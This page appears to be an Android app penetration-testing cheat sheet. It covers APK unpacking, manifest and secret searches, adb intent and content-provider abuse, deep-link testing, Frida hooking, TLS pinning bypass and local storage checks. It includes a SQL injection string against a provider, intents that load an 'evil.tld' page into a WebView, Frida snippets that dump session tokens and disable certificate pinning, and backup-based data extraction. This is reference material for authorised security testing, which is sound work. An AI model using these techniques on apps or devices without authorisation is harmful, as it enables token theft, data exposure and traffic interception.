---
title: "Android Security Cheat Sheet: APKs, Frida and TLS Pinning"
description: >-
  Android app testing commands for APK inspection, manifests, exported components, deep links, Frida, TLS pinning and local storage checks.
icon: android
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Android App Security

## Android App Security — Cheat Sheet

{% hint style="info" %}
**What is Android App Security?**

Android application security examines how an APK exposes data and functionality through its manifest, components, network configuration, runtime code, and device storage.
{% endhint %}

<details open>

<summary>APK Acquisition &amp; Unpacking</summary>

{% code title="Modern apps ship as App Bundles, so expect base.apk plus split_config.*.apk" overflow="wrap" %}
```bash
adb shell pm path com.target.app
```
{% endcode %}

{% code title="Use the exact path printed by &#x27;pm path&#x27;; the hashed dir name changes per install" overflow="wrap" %}
```bash
adb pull /data/app/~~xQ../com.target.app-1/base.apk ./base.apk
```
{% endcode %}

{% code title="Best for editing/rebuilding; gives readable manifest + smali, not Java" overflow="wrap" %}
```text
apktool d base.apk -o out/
```
{% endcode %}

{% code title="Rebuilt APKs are unsigned — you must zipalign + apksigner before install" overflow="wrap" %}
```text
apktool b out/ -o patched.apk
```
{% endcode %}

{% code title="jadx-gui is the fastest way to grep logic and follow method cross-references" overflow="wrap" %}
```text
jadx -d jadx-out/ base.apk   # or: jadx-gui base.apk
```
{% endcode %}

{% code title="Native code often hides crypto/keys; flutter apps put logic in libapp.so" overflow="wrap" %}
```bash
unzip -o base.apk -d unzipped/ && ls unzipped/lib/
```
{% endcode %}

{% code title="Useful fallback when jadx fails to decompile heavily obfuscated classes" overflow="wrap" %}
```text
d2j-dex2jar.sh classes.dex -o app.jar
```
{% endcode %}

</details>

<details open>

<summary>Static Analysis — Manifest &amp; Secrets</summary>

{% code title="On API 31+ any component with an intent-filter must set exported explicitly — review every one" overflow="wrap" %}
```bash
grep -nE 'android:exported="true"' out/AndroidManifest.xml
```
{% endcode %}

{% code title="debuggable lets run-as read app data; allowBackup lets &#x27;adb backup&#x27; exfiltrate it" overflow="wrap" %}
```bash
grep -nE 'android:debuggable="true"|usesCleartextTraffic="true"|allowBackup="true"' out/AndroidManifest.xml
```
{% endcode %}

{% code title="AIza... = Google API key; check strings.xml, BuildConfig, and assets/" overflow="wrap" %}
```bash
grep -rniE 'api[_-]?key|secret|password|token|bearer|aws_|AIza' jadx-out/ unzipped/res/
```
{% endcode %}

{% code title="Fast first pass; always validate hits manually to weed out false positives" overflow="wrap" %}
```text
apkleaks -f base.apk
```
{% endcode %}

{% code title="Tells you which domains are pinned and whether user CAs are trusted" overflow="wrap" %}
```bash
grep -rn 'network_security_config' out/AndroidManifest.xml && cat out/res/xml/network_security_config.xml
```
{% endcode %}

{% code title="Misconfigured Firebase rules are a classic mobile-to-backend data exposure" overflow="wrap" %}
```bash
grep -rniE 'firebaseio\.com|firebasedatabase\.app' jadx-out/ unzipped/
```
{% endcode %}

{% code title="MobSF gives a full static report; mobsfscan/semgrep is the CI-friendly subset" overflow="wrap" %}
```text
semgrep --config p/mobsfscan jadx-out/   # or run mobsf on the APK
```
{% endcode %}

</details>

<details open>

<summary>ADB &amp; Component / Intent Abuse</summary>

{% code title="Classic broken-access-control: reach internal screens without logging in" overflow="wrap" %}
```bash
adb shell am start -n com.target.app/.AdminActivity
```
{% endcode %}

{% code title="If the activity loads the extra into a WebView you may get XSS/exfil or token theft" overflow="wrap" %}
```bash
adb shell am start -n com.target.app/.WebActivity --es url 'https://evil.tld'
```
{% endcode %}

{% code title="Receivers that act on untrusted broadcasts enable privilege/state manipulation" overflow="wrap" %}
```bash
adb shell am broadcast -a com.target.app.ACTION_SYNC --es token AAA
```
{% endcode %}

{% code title="Try sub-paths and append &#x27;/../&#x27; for path-traversal into other provider tables" overflow="wrap" %}
```bash
adb shell content query --uri content://com.target.app.provider/users
```
{% endcode %}

{% code title="Providers backed by SQLiteDatabase.query() are frequently injectable" overflow="wrap" %}
```bash
adb shell content query --uri content://com.target.app.provider/users --where "id='1' OR '1'='1'"
```
{% endcode %}

{% code title="drozer&#x27;s app.provider.* modules automate provider read/inject/traversal testing" overflow="wrap" %}
```bash
drozer console connect  then: run app.activity.info -a com.target.app
```
{% endcode %}

{% code title="Often stores session tokens, PINs, and &#x27;remember me&#x27; creds in plaintext" overflow="wrap" %}
```bash
adb shell run-as com.target.app cat /data/data/com.target.app/shared_prefs/*.xml
```
{% endcode %}

</details>

<details open>

<summary>Deep Links &amp; App Links</summary>

{% code title="Maps the deep-link attack surface — every scheme/host is a remote entry point" overflow="wrap" %}
```bash
adb shell dumpsys package com.target.app | grep -A3 -iE 'Schemes|Authorities|android.intent.action.VIEW'
```
{% endcode %}

{% code title="Test for auth bypass, open-redirect-to-WebView, and unvalidated token handling" overflow="wrap" %}
```bash
adb shell am start -W -a android.intent.action.VIEW -d 'targetapp://reset?token=ATTACKER'
```
{% endcode %}

{% code title="App Links are autoVerify https; weak param validation = business-logic abuse" overflow="wrap" %}
```bash
adb shell am start -a android.intent.action.VIEW -d 'https://target.com/pay?amount=1'
```
{% endcode %}

{% code title="Missing/misconfigured assetlinks.json lets a malicious app hijack the https links" overflow="wrap" %}
```bash
curl -s https://target.com/.well-known/assetlinks.json | jq .
```
{% endcode %}

{% code title="If addJavascriptInterface is exposed, arbitrary URL load can reach native methods" overflow="wrap" %}
```bash
adb shell am start -a android.intent.action.VIEW -d 'targetapp://webview?url=https://evil.tld/x.html'
```
{% endcode %}

{% code title="Pairs well with intent-injection findings to show real-world impact in a report" overflow="wrap" %}
```text
Build a clickable PoC: <a href="targetapp://reset?token=ATTACKER">tap</a>
```
{% endcode %}

</details>

<details open>

<summary>Frida — Runtime Instrumentation</summary>

{% code title="Push the matching-arch frida-server to /data/local/tmp and run it as root first" overflow="wrap" %}
```text
frida-ps -Uai   # list installed/running apps on the USB device
```
{% endcode %}

{% code title="-f spawns (early hook); use &#x27;-U -n com.target.app&#x27; to attach to a running process" overflow="wrap" %}
```bash
frida -U -f com.target.app -l hook.js --no-pause
```
{% endcode %}

{% code title="Core pattern — overload-aware hooking reveals plaintext before encryption" overflow="wrap" %}
```javascript
Java.perform(function(){ var c=Java.use('com.target.app.Crypto'); c.encrypt.implementation=function(s){ console.log('[+] enc input:',s); return this.encrypt(s); }; });
```
{% endcode %}

{% code title="Great for ripping session tokens/keys out of objects already in memory" overflow="wrap" %}
```javascript
Java.choose('com.target.app.Session', { onMatch:function(o){ console.log('token=', o.token.value); }, onComplete:function(){} });
```
{% endcode %}

{% code title="objection&#x27;s &#x27;android root disable&#x27; covers common RootBeer / build-prop checks" overflow="wrap" %}
```bash
frida -U -n com.target.app --runtime=v8 -l rootbypass.js
```
{% endcode %}

{% code title="objection wraps Frida — fast for enumerating which methods touch sensitive data" overflow="wrap" %}
```bash
objection -g com.target.app explore  then: android hooking watch class com.target.app.Login
```
{% endcode %}

{% code title="Reveals key aliases, then &#x27;android keystore watch&#x27; logs Keystore API calls" overflow="wrap" %}
```text
android keystore list   (inside objection)
```
{% endcode %}

</details>

<details open>

<summary>SSL/TLS Pinning Bypass</summary>

{% code title="First thing to try — covers the vast majority of OkHttp/Java pinning" overflow="wrap" %}
```bash
frida -U -f com.target.app -l frida-multiple-unpinning.js --no-pause
```
{% endcode %}

{% code title="Quick win when you don&#x27;t want to manage a standalone script" overflow="wrap" %}
```bash
objection -g com.target.app explore  then: android sslpinning disable
```
{% endcode %}

{% code title="Works for non-pinned apps on API 24+ that ignore the user trust store by default" overflow="wrap" %}
```text
<network-security-config><base-config><trust-anchors><certificates src="user"/></trust-anchors></base-config></network-security-config>
```
{% endcode %}

{% code title="Needed since API 24, apps don&#x27;t trust user CAs unless configured; remount /system rw first" overflow="wrap" %}
```bash
openssl x509 -inform DER -in burp.der -out burp.pem  && hash=$(openssl x509 -inform PEM -subject_hash_old -in burp.pem | head -1) && adb push burp.pem /system/etc/security/cacerts/$hash.0
```
{% endcode %}

{% code title="Use when an app wraps OkHttp oddly or strips it — hook the exact overload" overflow="wrap" %}
```javascript
Java.use('okhttp3.CertificatePinner').check.overload('java.lang.String','java.util.List').implementation=function(){ return; };
```
{% endcode %}

{% code title="Pinning bypass is pointless until intercepting; clear with &#x27;http_proxy :0&#x27; after" overflow="wrap" %}
```bash
adb shell settings put global http_proxy 192.168.1.50:8080   (or use Wi-Fi proxy / adb reverse tcp:8080 tcp:8080)
```
{% endcode %}

</details>

<details open>

<summary>Local Storage, Keystore &amp; Crypto</summary>

{% code title="SQLCipher-encrypted DBs need the key — hook the open() call with Frida to recover it" overflow="wrap" %}
```bash
adb shell run-as com.target.app sqlite3 databases/app.db '.tables' '.dump'
```
{% endcode %}

{% code title="Pre-API-31 vector; demonstrates data-at-rest exposure without root" overflow="wrap" %}
```bash
adb backup -f data.ab com.target.app && dd if=data.ab bs=1 skip=24 | zlib-flate -uncompress | tar xvf -
```
{% endcode %}

{% code title="Reveals hardcoded keys and ECB/static-IV misuse that break EncryptedSharedPreferences claims" overflow="wrap" %}
```text
Hook javax.crypto.spec.SecretKeySpec.$init and Cipher.doFinal with Frida
```
{% endcode %}

{% code title="Keys without setUserAuthenticationRequired can be used by any code in the app process" overflow="wrap" %}
```text
Check KeyGenParameterSpec: setUserAuthenticationRequired / setInvalidatedByBiometricEnrollment
```
{% endcode %}

{% code title="Match against assetlinks.json/SafetyNet; v1-only signing is downgrade-attackable" overflow="wrap" %}
```text
keytool -list -printcert -jarfile base.apk   (or: apksigner verify --print-certs base.apk)
```
{% endcode %}

{% code title="External storage is readable by other apps/users — sensitive files there leak" overflow="wrap" %}
```bash
grep -rniE 'MODE_WORLD_READABLE|MODE_WORLD_WRITEABLE|getExternalFilesDir|getExternalStorage' jadx-out/
```
{% endcode %}

{% code title="Many apps ship the library but still write tokens with plain SharedPreferences" overflow="wrap" %}
```text
Inspect EncryptedSharedPreferences / Jetpack Security usage vs. plain getSharedPreferences
```
{% endcode %}

</details>
